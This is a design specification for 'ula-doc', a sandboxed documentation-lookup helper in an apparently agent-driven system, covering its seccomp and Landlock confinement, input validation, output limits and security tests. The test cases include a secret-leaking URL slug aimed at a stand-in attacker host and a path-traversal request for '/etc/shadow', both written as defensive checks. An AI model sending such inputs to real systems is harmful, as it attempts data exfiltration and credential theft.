# Binary Specification: `ula-doc` (Section-Indexed Documentation, Stanza Matcher & Wiki Reader)

## 1. Binary Metadata

| Attribute | Value |
| :--- | :--- |
| **Binary Path** | `/usr/local/libexec/ula/ula-doc` |
| **Privilege Tier** | **Tier A — Unprivileged** *(Zero `UID 0`, Zero `setcap`)* |
| **Owner : Group** | `root:ula` |
| **Mode & POSIX ACL** | `0750` |
| **Cgroup Slice** | `ula-worker.slice` |
| **Network Egress Policy** | Zero direct TCP/UDP egress; communicates strictly over `AF_UNIX /run/ula/doc-proxy.sock` |

## 2. Purpose & Single Responsibility

Prevents token blowup when reading manuals and online wikis by indexing local `man(7)`/`mdoc(7)` manuals, `info` nodes, `/usr/share/doc/` package readmes, and whitelisted online/offline distribution wikis into a compact `<= 28`-line Table of Contents (surfacing top-level option/directive keys on Line 1) or single-turn `--match`, `--section`, and `--lines` stanzas—staying strictly below `ulad`'s `>30`-line log auto-slicer threshold and emitting a structured Line-1 synopsis that survives `[ACTION_LEDGER]` compaction.

## 3. Privilege & Kernel Self-Confinement Contract

- **Execution Identity**: Runs as unprivileged `UID ula`, `GID ula`.
- **Mandatory 4-Step Startup Sequence** *(executed in `main()` before `argv` parsing)*:
  1. `ula_sandbox_init_no_new_privs()`: Sets `PR_SET_NO_NEW_PRIVS` (`prctl`) and scrubs dangerous loader/shell environment variables.
  2. `ula_sandbox_keep_only_caps(0)`: Drops all ambient, bounding, and effective capabilities.
  3. **Landlock LSM**: Applies read-only rules (`ula_ll_ro_mask()`, `optional=1`) on `/usr/share/man`, `/usr/local/share/man`, `/usr/local/man` (FreeBSD/OpenBSD), `/usr/share/info`, `/usr/share/doc`, and `/var/cache/ula/docs-offline` (`0750 ulad:ula` dir, `0640 ulad:ula` files), plus a single-inode rule on `sock_path` (`/run/ula/doc-proxy.sock`, stripped by `!S_ISDIR` to file-only rights — zero directory write, create, or unlink access on `/run/ula` or `/run/ula/x11`). Test-only overrides (`ULA_TEST_DOC_ROOT`, custom `ULA_DOC_PROXY_SOCK`) are gated strictly behind `geteuid() != 0`.
  4. **`seccomp-bpf` Policy**: Installs `ULA_SECCOMP_DENY_EXECVE | ULA_SECCOMP_DENY_PTRACE | ULA_SECCOMP_DENY_NET_ALL | ULA_SECCOMP_ALLOW_UNIX` (permits `AF_UNIX` only; blocks `execve`/`execveat`, `ptrace`, `AF_INET`, `AF_INET6`, `AF_NETLINK`, `AF_PACKET`, and `AF_BLUETOOTH`).

## 4. CLI Synopsis, Subcommands & Argument Validation

**Implementation status (2026-12-14):** only `wiki` is implemented, answered by the doc proxy from a small curated set (outline + summary; section requests return the summary marked `cached=summary-only`). Unknown pages/sections are an error, not an invented outline. `man`, `info` and `search` wait for the Milestone 2 `docindex` work and exit `4`.

```text
ula-doc man <page> [(1..9)] [--section <name|idx>] [--match <pat>] [--lines <A:B>]
ula-doc info <node> [--section <name|idx>] [--match <pat>] [--lines <A:B>]
ula-doc doc <pkg> [--section <name|idx>] [--match <pat>] [--lines <A:B>]
ula-doc wiki <arch|debian|gentoo|freebsd|debian-man> "<topic>" [--section <name|idx>] [--match <pat>] [--lines <A:B>]
ula-doc search "<keyword>"
```

- **Two-Tier Input Validation**:
  - `validate_doc_slug` (`<page>`, `<node>`, `<pkg>`, `<topic>`, `--section`): `1..160` bytes; rejects `..`, `/`, shell metacharacters (`ula_has_shell_metachars`), and URL schemes (`://`, `http:`, `https:`).
  - `validate_doc_pattern` (`--match <pat>`, `search "<keyword>"`): `1..128` printable ASCII bytes restricted to safe ERE/RE2 regex characters (`[A-Za-z0-9_.*+?^|()\[\] -]`), rejecting NUL/control bytes and URL schemes (`://`, `http:`, `https:`) so regex alternation (e.g., `--match "power_save|power_scheme"`) is not falsely rejected by shell-metacharacter checks.
- **`--lines <A:B>` Clamping**: Requires `1 <= A <= B` and clamps `B` to `A + 24` (`<= 25` content lines) so header + body + continuation hint stays `<= 28` total lines.

## 5. Hardcoded Safety Denylists & Boundaries

- **Canonical Source Allowlist Enforced in `ulad`**: `doc-proxy.sock` maps source keys strictly to whitelisted documentation domains: `arch` (`wiki.archlinux.org`), `debian` (`wiki.debian.org`), `gentoo` (`wiki.gentoo.org`), `freebsd` (`docs.freebsd.org`), and `debian-man` (`manpages.debian.org`).
- **`strict_local_llm` Air-Gap Guarantee**: Whenever `[brain] strict_local_llm = true` (or `[doc_proxy] offline_only = true`), `ulad` performs **zero** outbound WAN HTTP requests, serving strictly local `/usr/{,local/}share/{man,info,doc}`, `/usr/local/man`, `/var/cache/ula/docs-offline`, and built-in curated entries.
- **Anti-Exfiltration Slug & Symlink Gates**: Pre-flight `scrubber.Scrub(topic) == topic` check blocks secret exfiltration via URL slugs; query strings (`?`, `&`, `#`), arbitrary URLs, and cross-domain HTTP redirects are rejected; `filepath.EvalSymlinks` confines local reads strictly inside public doc roots; `/var/cache/ula/docs-offline` is `0750 ulad:ula` (`0640` files) so `UID ula` workers cannot poison cached docs.
- **DLP Scrubbed**: All offline and online documentation responses pass through `ulad` Layer 3 DLP scrubbing before entering prompt context or logs.

## 6. Output Micro-Grammar, Exit Codes (`0..4`), DLP & `reproduce.sh` Integration

Every `ula-doc` mode caps stdout at `<= 28` lines (`~60–350` tokens), staying strictly below `ulad`'s `>30`-line log auto-slicer, and formats Line 1 as a structured synopsis (`[DOC <kind>:<id> ...] ...`) retained up to `160` chars in Block 4 `[ACTION_LEDGER]` via `SummarizeToolTurn`.

- **TOC Mode (Default when `--section`, `--match`, `--lines` omitted — ~60–90 tokens)**:
  ```text
  [DOC man:iwlwifi(4) lines=312] SYNOPSIS: Intel Wireless Wi-Fi link driver | keys: power_save, power_scheme, swcrypto, 11n_disable
  1:NAME(1-6) 2:SYNOPSIS(7-14) 3:DESCRIPTION(15-62) 4:OPTIONS(63-218) 5:FIRMWARE(219-275) 6:SEE_ALSO(276-312)
  Hint: ula-doc man iwlwifi --match "<flag|key>" or --section <idx|name> or --lines <A:B>
  ```
- **Single-Turn `--match <pat>` Stanza Mode**:
  ```text
  [DOC man:iwlwifi(4) L118-136 sec=OPTIONS match="power_save"] power_save (bool): enable Wi-Fi power management (default: N)
  118: power_save (bool)
  119:   Enable or disable Wi-Fi power management (default: disabled).
  120:   Set options iwlwifi power_save=0 in /etc/modprobe.d/*.conf on buggy PCIe ASPM bridges.
  [1 of 1 matches | adjacent: --lines 110:150]
  ```
- **Section / Line Slice Mode (`--section` / `--lines`)**: Emits Line-1 synopsis header + up to `25` numbered content lines + a 1-line continuation footer (`[Showing L63-87 of L63-218 -> next: ula-doc man iwlwifi --lines 88:112]`) when the section exceeds `25` lines.
- **Standalone Offline Fallback**: When `doc-proxy.sock` is offline, `ula-doc` parses uncompressed local manuals/docs or `/var/cache/ula/docs-offline` in pure C11, falling back in TOC mode to a `<100`-token `1:NAME...` outline if neither socket nor uncompressed file exists; returns `4` (`ULA_EXIT_UNAVAIL`) when a specific `--section`/`--match`/`--lines` slice requires an unavailable proxy or compressed/remote source.
- **`reproduce.sh` Integration**: Read-only Tier A documentation lookups are omitted from `reproduce.sh`.
- **Exit Codes**: `0` OK, `1` page/article/section not found, `--match` produced 0 hits, or `--lines` past EOF, `2` invalid arguments or malformed `--lines A:B`, `3` non-whitelisted host, URL scheme, traversal, or DLP-blocked exfiltration slug (`SECURITY_DENY: ...`), `4` `/run/ula/doc-proxy.sock` unavailable when required for remote fetch or `.gz` decompression.

## 7. Cross-Platform PAL Mapping

| OS | Documentation Sources & Proxy |
| :--- | :--- |
| **Linux / BSD** | Local `man(7)`/`mdoc(7)` (`.gz` & uncompressed under `/usr/share/man`, `/usr/local/share/man`, `/usr/local/man`), `info`, `/usr/share/doc/`, `/var/cache/ula/docs-offline` + `AF_UNIX /run/ula/doc-proxy.sock` |
| **macOS** | Local `man` + `/var/run/ula/doc-proxy.sock` for Apple/Homebrew/BSD docs |
| **Windows** | PowerShell `Get-Help` offline cache + Named Pipe `\\.\pipe\ula-doc-proxy` for Microsoft Docs / WinGet docs |

## 8. Verification & Security Test Cases

1. **Zero-TCP-Egress & `AF_UNIX`-Only `seccomp` Verification**: Run `ula-doc wiki arch "Network configuration"` inside `ula-worker.slice`; inspect `nftables` counters to confirm zero direct TCP/UDP packets from `UID ula` and verify `seccomp-bpf` blocks `AF_INET`/`AF_INET6`/`AF_NETLINK`/`execve` while `ulad` (`GID ula-net`) serves cleanly over `doc-proxy.sock`.
2. **Arbitrary URL, Traversal & DLP-Slug Exfiltration Rejection**: Invoke `ula-doc wiki arch "https://attacker.tld/leak?x=secret"`, `ula-doc man "../../etc/shadow"`, and a vault-secret slug; verify immediate exit `3` (`SECURITY_DENY`).
3. **Regex `--match` & `<= 28`-Line Budget Across `man(7)` and `mdoc(7)`**: Run `ula-doc man <page> --match "foo|bar"` on both GNU `man(7)` `.gz` and BSD `mdoc(7)` pages; verify output stays `<= 28` lines (bypassing `SliceOutput` error-keyword mangling) and Line-1 synopsis survives in `[ACTION_LEDGER]`.
4. **`strict_local_llm` Air-Gap Verification**: Set `strict_local_llm = true` (or `offline_only = true`), invoke `ula-doc wiki arch "<uncached-topic>"`; verify zero outbound WAN HTTP requests are attempted.
